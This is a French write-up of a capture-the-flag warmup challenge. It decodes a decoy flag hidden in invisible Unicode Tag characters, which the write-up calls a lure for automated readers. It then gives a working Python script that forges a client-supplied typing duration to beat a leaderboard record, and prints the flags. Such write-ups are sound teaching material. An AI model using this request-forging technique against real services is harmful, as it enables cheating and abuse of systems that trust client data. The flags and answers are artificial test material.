# mechanical keyboard — warmup (id 71)

> my keyboard has a gaming mode so this should be easy

**Auteur :** bl0rph
**Service :** https://warmup-mechanical-keyboard.challenges.bsides.shellmates.club

Le site est un petit jeu de frappe : on charge un passage via `/api/race`, on tape le texte, et le client envoie le résultat à `/api/result`. Le leaderboard affiche un record à **50 000 wpm** ; il faut le battre pour obtenir le flag.

## Le faux flag caché dans les Tags Unicode

En ouvrant la page, on tombe vite sur un piège : un long texte invisible composé de caractères Unicode de la zone *Tags* (U+E0000–U+E007F) est caché dans le HTML, par exemple après « leaderboard ». On peut le décoder en retirant l'offset `0xE0000` de chaque caractère :

```bash
python3 - <<'PY'
data = open("kb.html", encoding="utf-8").read()
print("".join(chr(ord(c)-0xE0000) for c in data
              if 0xE0000 <= ord(c) <= 0xE007F and 0x20 <= ord(c)-0xE0000 <= 0x7e))
PY
# shellmates{mk_l34d3rb04rd_r34d_wh0l3s4l3}
```

Ce n'est **pas** le vrai flag : c'est un leurre pour les lecteurs automatiques (le même type de leurre existe sur d'autres pages de l'événement). Le vrai jeu est dans l'application, et le flag sérieux est renvoyé par le serveur quand le record est battu.

## Un chronomètre fourni par le client

Le JavaScript `static/game.js` révèle le fonctionnement :

- `GET /api/race` renvoie un passage et un jeton signé `race` ;
- quand le texte est entièrement tapé, le client fait :

```js
fetch("/api/result", {
  method: "POST",
  headers: { "Content-Type": "application/json" },
  body: JSON.stringify({ race, text: typed, duration_ms: durationMs }),
});
```

Le serveur recalcule les WPM à partir de `text` et de `duration_ms`. Le commentaire du code client dit même : « Once finished, round the time the same way the submission does ». Autrement dit, **la durée est fournie par le client** et le serveur ne vérifie pas qu'elle correspond à un temps réel d'écriture.

Pour un passage de 238 caractères (sans espaces comptés différemment : 47,6 « mots » de 5 caractères), avec `duration_ms = 57` :

```text
wpm = (238 / 5) / (57 / 60000) ≈ 50 105 wpm
```

C'est juste au-dessus du record de 50 000 wpm, avec une marge suffisante pour que l'arrondi ne pose pas de problème.

## Battre le record en une requête

Le script récupère donc une course via `/api/race`, puis poste le texte exact accompagné de `duration_ms: 57` sur `/api/result`, et lit le flag dans la réponse. On le lance avec :

```bash
python3 challenges/warmup/mechanical-keyboard/solve.py
```

Réponse du serveur :

```json
{
  "beat": true,
  "flag": "shellmates{MY_KEYB04RD_H4S_M0RE_H0RSEP0WER_THAN_Y0UR_ENT1RE_GAM1NG_SETUP}",
  "message": "New record. thock_prophet has been informed.",
  "record": 50000,
  "wpm": 50105
}
```

Le champ `beat` passe à `true`, `wpm` vaut bien `50105`, et le serveur renvoie le flag dans le même JSON. Le script accepte aussi une URL de base en argument (`sys.argv[1]`) s'il faut viser une autre instance.

## Le script de résolution

```python
#!/usr/bin/env python3
"""mechanical keyboard (id 71) — solveur.

Le client envoie au serveur le texte exact et une duree en millisecondes ;
le serveur calcule les WPM et renvoie le flag si le record de 50 000 WPM est
battu. On recupere une course (texte + jeton signe), puis on poste le texte
complet avec duration_ms=57 (~50 105 WPM pour 238 caracteres).
"""
import requests, urllib3, sys
urllib3.disable_warnings()

BASE = sys.argv[1] if len(sys.argv) > 1 else "https://warmup-mechanical-keyboard.challenges.bsides.shellmates.club"
s = requests.Session(); s.verify = False; s.headers.update({"Connection": "close"})
race = s.get(BASE + "/api/race").json()
payload = {"race": race["race"], "text": race["text"], "duration_ms": 57}
r = s.post(BASE + "/api/result", json=payload)
print(r.status_code, r.text)
if r.ok and r.json().get("flag"):
    print("[+] FLAG:", r.json()["flag"])
```

## Le flag

```text
shellmates{MY_KEYB04RD_H4S_M0RE_H0RSEP0WER_THAN_Y0UR_ENT1RE_GAM1NG_SETUP}
```
